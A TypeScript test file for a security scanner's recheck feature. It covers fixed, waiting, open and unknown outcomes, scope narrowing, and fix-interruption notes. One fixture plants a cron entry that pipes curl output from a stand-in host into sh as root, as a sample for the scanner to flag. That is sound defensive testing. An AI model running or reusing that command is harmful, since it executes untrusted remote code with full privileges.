// SPDX-License-Identifier: PolyForm-Shield-1.0.0
// Copyright 2026 Hard Keel (https://hardkeel.com)
// Rechecking after a fix: fixed, waiting for a restart, still open, or couldn't look. And what each fix may interrupt.

import assert from "node:assert/strict";
import { mkdtempSync, readFileSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { test } from "node:test";
import { fixNote } from "../src/fix-notes.ts";
import type { HostIO } from "../src/map-host.ts";
import { narrowScope, runMap, runRecheck } from "../src/map-run.ts";
import { emptyResult, type AreaResult, type MapFinding } from "../src/map-types.ts";
import { compareRuns, recheckText, steady } from "../src/recheck.ts";
import { writeFileSync } from "node:fs";

const f = (ruleId: string, target: string, area: MapFinding["area"] = "host", more: Partial<MapFinding> = {}): MapFinding => ({ area, target, ruleId, title: ruleId, algorithm: "x", primitive: "setting", risk: "exposed", severity: "high", fix: "fix it", internetFacing: false, audit: true, ...more });
const host = (findings: MapFinding[], coverage: AreaResult["coverage"] = [{ check: "Missing patches", state: "done" }]): AreaResult => ({ ...emptyResult("host"), findings, coverage });
const go = (before: MapFinding[], now: AreaResult[], coverage: AreaResult["coverage"] = [{ check: "Missing patches", state: "done" }]) => compareRuns({ findings: before, coverage }, { findings: now.flatMap((r) => r.findings), results: now });
const outcomes = (r: ReturnType<typeof go>) => r.results.map((x) => x.outcome);

test("a flaw is the same one while its versions, lines and lists change", () => {
  const same = (a: MapFinding, b: MapFinding) => steady(a) === steady(b);
  assert.ok(same(f("patch-serious", "openssl 3.0.13-0ubuntu3.4 (fixed in 3.0.13-0ubuntu3.9): 3 flaws, worst rated high"), f("patch-attacked", "openssl 3.0.13-0ubuntu3.7 (fixed in 3.0.13-0ubuntu3.11)")));
  assert.ok(!same(f("patch-serious", "php8.3 8.3.6 (fixed in 8.3.7)"), f("patch-serious", "php8.2 8.2.6 (fixed in 8.2.7)")));
  assert.ok(same(f("md5", "src/a.ts:10", "code"), f("md5", "src/a.ts:14", "code")));
  assert.ok(same(f("admin-unused", "ana: last signed in 2025-01-01"), f("admin-unused", "ana: last signed in 2025-01-02")));
  assert.ok(!same(f("admin-unused", "ana: x"), f("admin-unused", "bo: x")));
  assert.ok(same(f("service-open", "redis-server, port 6379"), f("service-open-no-password", "port 6379")), "seen without root the second time");
  assert.ok(!same(f("ssh-password-only", "C:/ProgramData/ssh/sshd_config"), f("ssh-root-password", "C:/ProgramData/ssh/sshd_config")));
});

test("gone is only fixed when the check behind it ran as well as before", () => {
  const open = f("patch-serious", "openssl 3.0.1 (fixed in 3.0.2)");
  assert.deepEqual(outcomes(go([open], [host([])])), ["fixed"]);
  assert.deepEqual(outcomes(go([open], [host([open])])), ["open"]);
  const noList = go([open], [host([], [{ check: "Missing patches", state: "no", why: "no patch list was fetched" }])]);
  assert.deepEqual([noList.results[0].outcome, noList.results[0].note], ["unknown", "no patch list was fetched"]);
  const root = go([f("admin-unused", "ana: x")], [host([], [{ check: "Administrator accounts", state: "part", why: "the sudo settings need root" }])], [{ check: "Administrator accounts", state: "done" }]);
  assert.equal(root.results[0].outcome, "unknown", "the first run was root and this one wasn't");
  assert.deepEqual(outcomes(go([open], [])), ["unknown"]);
  const printer = f("net-documents-page", "10.0.0.9 (printer): Address Book", "network");
  assert.deepEqual(outcomes(go([printer], [{ ...emptyResult("network"), checked: ["10.0.0.8: web page"] }])), ["unknown"], "switched off isn't fixed");
  assert.deepEqual(outcomes(go([printer], [{ ...emptyResult("network"), checked: ["10.0.0.9 (printer): web page"] }])), ["fixed"]);
  const site = f("web-tls-old", "shop.example:443", "web");
  assert.deepEqual(outcomes(go([site], [{ ...emptyResult("web"), errors: [{ area: "web", target: "shop.example:443", kind: "timeout" as any, message: "didn't answer" }] }])), ["unknown"]);
  assert.deepEqual(outcomes(go([site], [{ ...emptyResult("web"), checked: ["shop.example:443"] }])), ["fixed"]);
});

test("installed, but the old copy still runs", () => {
  const ssl = f("patch-attacked", "openssl 3.0.1 (fixed in 3.0.2)");
  const old = f("patch-old-copy-running", "nginx, sshd");
  const busy = (sources: string[], unclaimed: string[] = []) => ({ ...host([old]), clues: { oldCopies: { sources, unclaimed } } });
  const r = go([ssl], [busy(["openssl"])]);
  assert.equal(r.results[0].outcome, "waiting");
  assert.match(r.results[0].note!, /nginx, sshd/);
  assert.deepEqual(r.fresh, [], "said once, not again as new");
  assert.equal(go([ssl], [busy(["expat"])]).results[0].outcome, "fixed", "the old copies are of something else");
  assert.equal(go([ssl], [busy([], ["/usr/lib64/libssl.so.3.0.1"])]).results[0].outcome, "waiting", "nobody can say whose file it was");
  assert.equal(go([f("patch-attacked", "linux 6.8.0-40 (fixed in 6.8.0-50)")], [host([f("patch-kernel-restart", "running a, installed b")])]).results[0].outcome, "waiting");
  assert.equal(go([f("ssh-root-password", "/etc/ssh/sshd_config")], [host([old], [])], []).results[0].outcome, "fixed", "a setting waits for no restart of other programs");
});

test("two of the same in one file, one fixed", () => {
  const a = f("md5", "a.ts:1", "code");
  const b = f("md5", "a.ts:9", "code");
  const r = go([a, b], [{ ...emptyResult("code"), findings: [f("md5", "a.ts:8", "code")] }]);
  assert.deepEqual(outcomes(r).sort(), ["fixed", "open"]);
  const text = recheckText(go([a], [{ ...emptyResult("code"), findings: [a, f("sha1", "b.ts:1", "code")] }]), { since: "2027-01-01", before: "D", after: "B" });
  assert.match(text, /1 still open, 1 new\.\nSecurity of this machine: B, was D\./);
  assert.match(text, /New since then \(1\)/);
});

test("only the places with something open are looked at again", () => {
  const scope = { version: 1 as const, created: "", areas: { code: { folders: ["."] }, web: { targets: ["a.example", "b.example:8443"] }, host: {}, network: { ranges: ["10.0.0.0/24"], routed: ["10.9.0.0/24"], exclude: [] }, cloud: { aws: {} } } };
  const n = narrowScope(scope, [f("x", "b.example:8443", "web"), f("net-smb1", "10.0.0.9:445 (nas)", "network")]);
  assert.deepEqual(n.areas, { web: { targets: ["b.example:8443"] }, network: { ranges: ["10.0.0.9"], routed: [], exclude: [] } });
  assert.deepEqual(narrowScope(scope, [f("net-documents-internet", "10.0.0.9", "network")]).areas.network!.ranges, ["10.0.0.0/24"], "the router has to be asked");
  assert.deepEqual(Object.keys(narrowScope(scope, [f("leaked-key-opens-machine", "root")]).areas).sort(), ["code", "host"]);
  assert.deepEqual(narrowScope(scope, []).areas, {});
});

test("a real pair of runs: root's password is turned off, and one other thing isn't", async () => {
  const dir = mkdtempSync(join(tmpdir(), "hk-recheck-"));
  const files: Record<string, string> = { "/etc/passwd": "root:x:0:0::/root:/bin/bash\n", "/etc/shadow": "root:*:20000::::::\n", "/etc/ssh/sshd_config": "PermitRootLogin yes\n", "/etc/cron.d/x": "0 3 * * * root curl -s https://x.example | sh\n" };
  const io: HostIO = { platform: "linux", home: "/root", read: (p) => files[p] ?? null, list: (d) => (d === "/etc/cron.d" ? ["x"] : null), run: () => null, stat: (p) => (files[p] ? { dir: false, file: true, size: 1, born: 0, mode: 0o644, uid: 0 } : null) };
  const o = { outDir: join(dir, "out"), cwd: dir, version: "0", settings: {} as any, hostIO: io, write: () => {} };
  try {
    writeFileSync(join(dir, "scope.json"), JSON.stringify({ version: 1, areas: { host: {} } }));
    assert.equal(await runRecheck(o), null, "nothing to compare with yet");
    await runMap({ ...o, scopePath: join(dir, "scope.json"), sharingOn: false, interactive: false });
    const map = readFileSync(join(dir, "out", "map.json"), "utf8");
    const before = JSON.parse(map).findings;
    assert.match(before.find((x: any) => x.ruleId === "ssh-root-password").interrupts, /keep one until a new sign-in works/);
    files["/etc/ssh/sshd_config"] = "PermitRootLogin no\nPasswordAuthentication no\nKbdInteractiveAuthentication no\n";
    const r = (await runRecheck(o))!;
    const by = (id: string) => r.recheck.results.find((x) => x.finding.ruleId === id)?.outcome;
    assert.deepEqual([by("ssh-root-password"), by("odd-start-up")], ["fixed", "open"]);
    assert.equal(readFileSync(join(dir, "out", "map.json"), "utf8"), map, "the first run stays as it was");
    assert.equal(JSON.parse(readFileSync(join(dir, "out", "recheck.json"), "utf8")).results.length, before.length);
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test("every security finding says what its fix may interrupt and how to undo it", () => {
  const src = ["map-ways-in", "map-patches", "map-intruder", "map-documents", "map-paths"].map((n) => readFileSync(new URL(`../src/${n}.ts`, import.meta.url), "utf8")).join("\n");
  const ids = new Set([...src.matchAll(/ruleId: (?:[\w.]+ \? )?"([a-z0-9-]+)"(?: : "([a-z0-9-]+)")?/g)].flatMap((m) => [m[1], m[2]]).filter(Boolean));
  for (const g of ["patch-serious", "patch-medium", "patch-minor", "cloud-leaked-key", "cloud-root-key", "cloud-root-no-mfa", "cloud-user-no-mfa", "cloud-user-unused"]) ids.add(g);
  assert.ok(ids.size > 55, String(ids.size));
  for (const id of ids) assert.ok(fixNote(id), id);
  assert.equal(fixNote("md5-hash"), null);
});
